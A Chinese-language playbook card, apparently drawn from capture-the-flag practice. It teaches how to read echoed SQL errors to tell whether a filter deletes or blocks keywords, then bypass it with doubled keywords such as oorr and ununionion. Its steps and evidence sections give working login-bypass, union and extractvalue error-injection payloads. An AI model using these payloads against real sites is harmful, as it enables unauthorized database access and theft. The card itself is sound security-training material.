---
id: sqli-keyword-deletion-doublewrite-error-oracle
name: SQLi 关键字被「删除」而非拦截：用报错回显反推过滤形状 + 双写折叠绕过
description: 报错原文回显时，用「报错 near '...' 里少了什么」判定关键字是被删除还是被拦截，再用 oorr/ununionion 双写折叠绕过，并注意 information_schema 因含 or 子串被连带删除。
tags: [web, harvested]
stage: search
domain: [web]
phase: expert
source: harvested
imported_at: 2026-12-03
---

# SQLi 关键字被「删除」而非拦截：用报错回显反推过滤形状 + 双写折叠绕过

## 触发信号
- 登录/查询接口单引号闭合后，页面把**数据库原始报错**整段回显（`You have an error in your SQL syntax ... near '...'`，且带 `your MariaDB server version` 之类字样）。
- 常规 payload `' or 1=1#`、`' union select 1,2,3#` 不返回拦截文案、也不返回 403，而是返回**语法错误**。
- 关键判据：报错里的 `near '...'` 片段**比你发送的少了一段**。例如发 `admin' or 1=1#` 报 `near '1=1#'` —— `or` 不见了，说明过滤是 `str_replace/preg_replace` 把关键字**删掉**，而不是 `preg_match` 拦截整个请求。

## 步骤
1. **先确认报错是 oracle**：发 `admin'`，若回显 `near '''` 或 `near ''` 即确认单引号闭合 + 报错回显。这一步决定后面所有判断都靠「报错文本里剩下什么」。
2. **逐词判定「删除 vs 拦截」**（一次一个词，别批量猜）：
   - 发 `admin' or 1=1#` → 报错 `near '1=1#'` ⇒ `or` 被**删除**。
   - 发 `admin' and 1=1#` → 报错 `near '1=1#'` ⇒ `and` 被删除。
   - 发 `admin' union select 1,2,3#` → 报错 `near '1,2,3#'` ⇒ `union select` 被删除。
   - 发 `admin' select 1#` → 若**不报错**（或正常执行）⇒ `select` 未被过滤。**必须单独测 `select`**，不要因为 `union select` 整体消失就以为 `select` 也被 ban。
3. **双写折叠绕过**（删除型过滤的通用解）：把关键字写成 `oorr`、`aandnd`、`ununionion`、`seselectect`、`frfromom`、`whwhereere`。删除一次后正好还原成 `or`/`and`/`union`/`select`/`from`/`where`。
   - 验证：`admin' oorr 1=1#` → 登录成功（或返回正常行），即双写生效。
4. **注意连带删除**：`information_schema` 含子串 `or`，会被同一个 `or` 规则吃掉变成 `infmation_schema`。必须写成 `infoorrmation_schema`。同理 `order by` 里的 `or` 会被删成 `der by`，改用 `group by` 或直接试列数。
5. **注释符**：`#`（URL 里 `%23`）与 `-- `（`--%20`，**后面必须带空格**）通常都可用；`#` 更省事。
6. 过滤形状摸清后，优先走**报错注入**（`extractvalue`/`updatexml` 一般不在黑名单里，先单独测一次），其次 union 回显，最后才时间盲注。

## 证据
- `admin' or 1=1#` → `Error!` 页回显 `... near '1=1#'`（`or` 消失）；`admin' oorr 1=1#` → `Login Success!`。
- `admin' union select 1,2,3#` → `near '1,2,3#'`；`admin' ununionion seselectect 1,2,3#` → 正常执行。
- `extractvalue(1,concat(0x7e,(select database())))` → `XPATH syntax error: '~geek'`，证明 `select` 与 `extractvalue` 均未被过滤。
- `... frfromom infoorrmation_schema.tables ...` → 成功回显表名列表；不双写 `or` 时该处报语法错。

## 坑
- **别把「报错」当成「被 WAF 拦」**：删除型过滤的典型表现是语法错误而非拦截页，看到 200 + 报错就应去读报错文本，而不是换编码/换攻击类。
- **`select` 与 `union select` 要分开测**：很多题只 ban `union`，`select` 完全可用，此时报错注入直接通，不必折腾 union 列数。
- **`information_schema` 的 `or` 是最常见的坑**：它被删不是被点名，而是子串命中；同理 `order`、`from`（不含 or，安全）、`where`（安全）。凡是含 `or`/`and` 的标识符都要双写。
- **双写只对「删除一次」有效**：若过滤是循环替换（`while(strpos(...))`），双写会塌成空串；此时改用大小写混写（`UnIoN`，若匹配大小写敏感）或 `/**/` 分隔（`un/**/ion`）。
- **`-- ` 少空格会失效**：`--` 后无空格在 MySQL 里不是注释，会继续报语法错，容易误判成注释被 ban。
- 响应若 gzip + chunked，批量探测的 snippet 会截断在 `<style>` 之后看不到报错文案，必须用 `Accept-Encoding: identity` 单发读全量 body。
